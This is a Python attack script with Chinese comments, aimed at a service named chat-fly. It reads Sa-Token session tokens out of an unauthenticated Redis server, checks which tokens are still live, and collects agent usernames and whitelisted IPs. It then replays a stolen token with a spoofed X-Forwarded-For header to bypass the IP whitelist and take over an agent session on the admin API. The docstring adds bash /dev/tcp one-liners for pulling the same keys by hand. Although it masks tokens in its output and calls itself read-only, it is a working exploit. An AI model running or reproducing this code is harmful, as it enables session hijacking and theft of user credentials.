#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
chat-fly Sa-Token 会话库数据收集 → 坐席会话接管（只读 + 单次投递验证）
适用：VPC 内可达一台无 AUTH 的 Redis（satoken:agent:* 族），且 apiv2.chat-fly.com 可直连。

用法:
  python3 chatfly_satoken_redis_harvest.py --redis <REDIS_HOST>:6379 \
      --api https://apiv2.chat-fly.com --out ./satoken_harvest.tsv
  # 只想数据收集不投递: 加 --no-deliver

输出 tsv 列: token(脱敏前缀) \t loginId \t username \t whitelist \t alive \t http_code \t verdict
纪律: 只发 PING / SCAN / GET satoken:agent:* ；绝不 SET/CONFIG/FLUSHALL。

------------------------------------------------------------------
附 A：Pod 内没有 redis-cli/nc 时的等價取证（bash /dev/tcp，实测可用）
------------------------------------------------------------------
# 定性 + 枚举 account 索引
bash -c 'exec 3<>/dev/tcp/<REDIS_HOST>/6379; \
  printf "PING\r\nSCAN 0 COUNT 5000 MATCH satoken:agent:account:*\r\n" >&3; \
  timeout 1 cat <&3'
#   预期: +PONG / *2 $4 0 *n satoken:agent:account:<loginId>:pc

# 三键映射（分批发，每批 sleep 0.3s 再 cat，否则单次 cat 截断）
bash -c 'exec 3<>/dev/tcp/<REDIS_HOST>/6379; \
  printf "GET satoken:agent:session:<loginId>\r\n" >&3; sleep 0.3; timeout 1 cat <&3'
bash -c 'exec 3<>/dev/tcp/<REDIS_HOST>/6379; \
  printf "GET satoken:agent:account:<loginId>:pc\r\n" >&3; sleep 0.3; timeout 1 cat <&3'
bash -c 'exec 3<>/dev/tcp/<REDIS_HOST>/6379; \
  printf "GET satoken:agent:token:<UUID>\r\n" >&3; sleep 0.3; timeout 1 cat <&3'

------------------------------------------------------------------
附 B：键布局（实测形态）
------------------------------------------------------------------
satoken:agent:session:<loginId>
   {"id":"<loginId>","type":"Account-Session","data":{
      "device":"pc","tenantId":"<tenant>","twoFactorEnabled":true,
      "uid":"<uid>","username":"<坐席邮箱>","whitelist":"<单个白名单IP>"}}
satoken:agent:account:<loginId>:pc
   <令牌 UUID>                      # loginId -> token 的索引
satoken:agent:token:<UUID>
   {"loginId":"<loginId>","device":"pc","createTime":<ts>,"activeTime":<ts>}
   # 值为 KICK_OUT 或空字符串 = 该票据已失效

判活：token 值是 JSON 且带 loginId → 有效；KICK_OUT → 死。
交付：Bearer <UUID> + X-Forwarded-For: <session.data.whitelist>
      POST https://apiv2.chat-fly.com/v1/admin/agent/agent_info  body {}
      200 {"code":0,"data":{"agentInfo":{...},"agentToken":"eyJ..."}} = 接管成立
"""
import argparse, json, socket, sys, ssl, urllib.request, re

RESP_BREAK = b"\r\n"


class Redis:
    """极简 RESP 客户端：够用即可，不依赖 redis-py。"""
    def __init__(self, host, port, timeout=6):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.f = self.s.makefile("rb")

    def cmd(self, *args):
        out = b"*%d\r\n" % len(args)
        for a in args:
            a = a if isinstance(a, bytes) else str(a).encode()
            out += b"$%d\r\n%s\r\n" % (len(a), a)
        self.s.sendall(out)
        return self._read()

    def _read(self):
        line = self.f.readline()
        if not line:
            raise ConnectionError("redis closed")
        t, body = line[:1], line[1:].strip()
        if t == b"+":
            return body.decode()
        if t == b"-":
            return Exception(body.decode())          # 错误原样返回，交由调用方判定
        if t == b":":
            return int(body)
        if t == b"$":
            n = int(body)
            if n == -1:
                return None
            data = self.f.read(n + 2)[:-2]
            return data.decode("utf-8", "replace")
        if t == b"*":
            n = int(body)
            return [self._read() for _ in range(n)] if n >= 0 else None
        raise ValueError("bad resp: %r" % line)


def mask(tok: str) -> str:
    return tok[:8] + "…<REDACTED>"


def scan_all(r, pattern, count=500, limit=5000):
    cur, keys = b"0", []
    while True:
        cur, batch = r.cmd("SCAN", cur, "MATCH", pattern, "COUNT", count)
        keys.extend(batch or [])
        if cur in (b"0", "0") or len(keys) >= limit:
            break
    return keys


def http_post(url, token, xff, body=b"{}", timeout=15):
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Authorization", "Bearer " + token)
    req.add_header("User-Agent", "Mozilla/5.0")
    if xff:
        req.add_header("X-Forwarded-For", xff)
    ctx = ssl.create_default_context()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, "ERR %r" % e


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--redis", required=True, help="host:port")
    ap.add_argument("--api", default="https://apiv2.chat-fly.com")
    ap.add_argument("--out", default="satoken_harvest.tsv")
    ap.add_argument("--max-keys", type=int, default=2000, help="单族最多枚举键数")
    ap.add_argument("--no-deliver", action="store_true")
    ap.add_argument("--probe-limit", type=int, default=5, help="最多投递验证多少个有效票据")
    a = ap.parse_args()

    host, port = a.redis.split(":")
    r = Redis(host, int(port))

    # ---- 第 1 步：定性（无 AUTH 才能继续）
    pong = r.cmd("PING")
    print("[1] PING ->", pong)
    if isinstance(pong, Exception):
        print("[!] Redis 需要认证（%s），本条不成立，停。" % pong)
        return 2
    print("[1] DBSIZE ->", r.cmd("DBSIZE"))
    sample = r.cmd("SCAN", "0", "COUNT", "8")
    print("[1] SCAN sample ->", sample)

    # ---- 第 2 步：数据收集 + 判活
    tkeys = scan_all(r, "satoken:agent:token:*", limit=a.max_keys)
    print("[2] token 键数 =", len(tkeys))
    alive, dead = [], []
    for k in tkeys:
        v = r.cmd("GET", k)
        if isinstance(v, Exception) or not v:
            continue
        if v == "KICK_OUT":
            dead.append(k); continue
        try:
            j = json.loads(v)
            if j.get("loginId"):
                alive.append((k, j["loginId"]))
        except Exception:
            pass
    print("[2] alive=%d dead(KICK_OUT)=%d" % (len(alive), len(dead)))

    # ---- 第 3 步：从 session 取 username / whitelist
    rows = []
    for k, login_id in alive:
        sess = r.cmd("GET", "satoken:agent:session:" + str(login_id))
        user = whitelist = tenant = uid = ""
        if isinstance(sess, str) and sess:
            try:
                d = json.loads(sess).get("data", {})
                user = d.get("username", ""); whitelist = d.get("whitelist", "")
                tenant = d.get("tenantId", ""); uid = d.get("uid", "")
            except Exception:
                pass
        rows.append({"key": k, "token": k.rsplit(":", 1)[-1], "loginId": login_id,
                     "username": user, "whitelist": whitelist, "tenantId": tenant, "uid": uid})

    # ---- 第 4 步：按 whitelist 作 XFF 投递，验证会话接管
    results = []
    if not a.no_deliver:
        probe = [x for x in rows if x["whitelist"]][: a.probe_limit]
        for x in probe:
            xff = x["whitelist"].split(",")[0].strip()
            code, body = http_post(a.api + "/v1/admin/agent/agent_info", x["token"], xff)
            try:
                j = json.loads(body); rc = j.get("code")
            except Exception:
                rc = None
            verdict = "OK" if (code == 200 and rc == 0) else ("WHITELIST?" if rc == 10001 else "FAIL")
            # 阴性对照 1：不带 XFF，期望 10001（证明白名单生效、你绕的是它）
            code0, body0 = http_post(a.api + "/v1/admin/agent/agent_info", x["token"], None)
            print("[4] %s | %s | xff=%s -> %s code=%s %s || no-xff -> %s %s"
                  % (mask(x["token"]), x["username"], xff, code, rc, verdict, code0, body0[:120]))
            x.update({"http_code": code, "verdict": verdict,
                      "no_xff_code": code0, "no_xff_body": body0[:200],
                      "resp_head": body[:200]})
            results.append(x)
            if verdict == "OK":
                break   # 一条成立即可，避免无谓放大

    # ---- 落盘（token 一律脱敏）
    with open(a.out, "w", encoding="utf-8") as f:
        f.write("token_masked\tloginId\tusername\twhitelist\thttp_code\tverdict\tno_xff\n")
        for x in rows:
            f.write("%s\t%s\t%s\t%s\t%s\t%s\t%s\n" % (
                mask(x["token"]), x["loginId"], mask(x["username"]), x["whitelist"],
                x.get("http_code", ""), x.get("verdict", "not-probed"), x.get("no_xff_body", "")))
    print("[=] 明细已写", a.out, "（token 已脱敏）")

    if not a.no_deliver and not results:
        print("[!] 没有带 whitelist 的有效票据可投递：可能 session 键已过期，或 whitelist 为 '*'（直接不带 XFF 试）。")
    return 0


if __name__ == "__main__":
    sys.exit(main())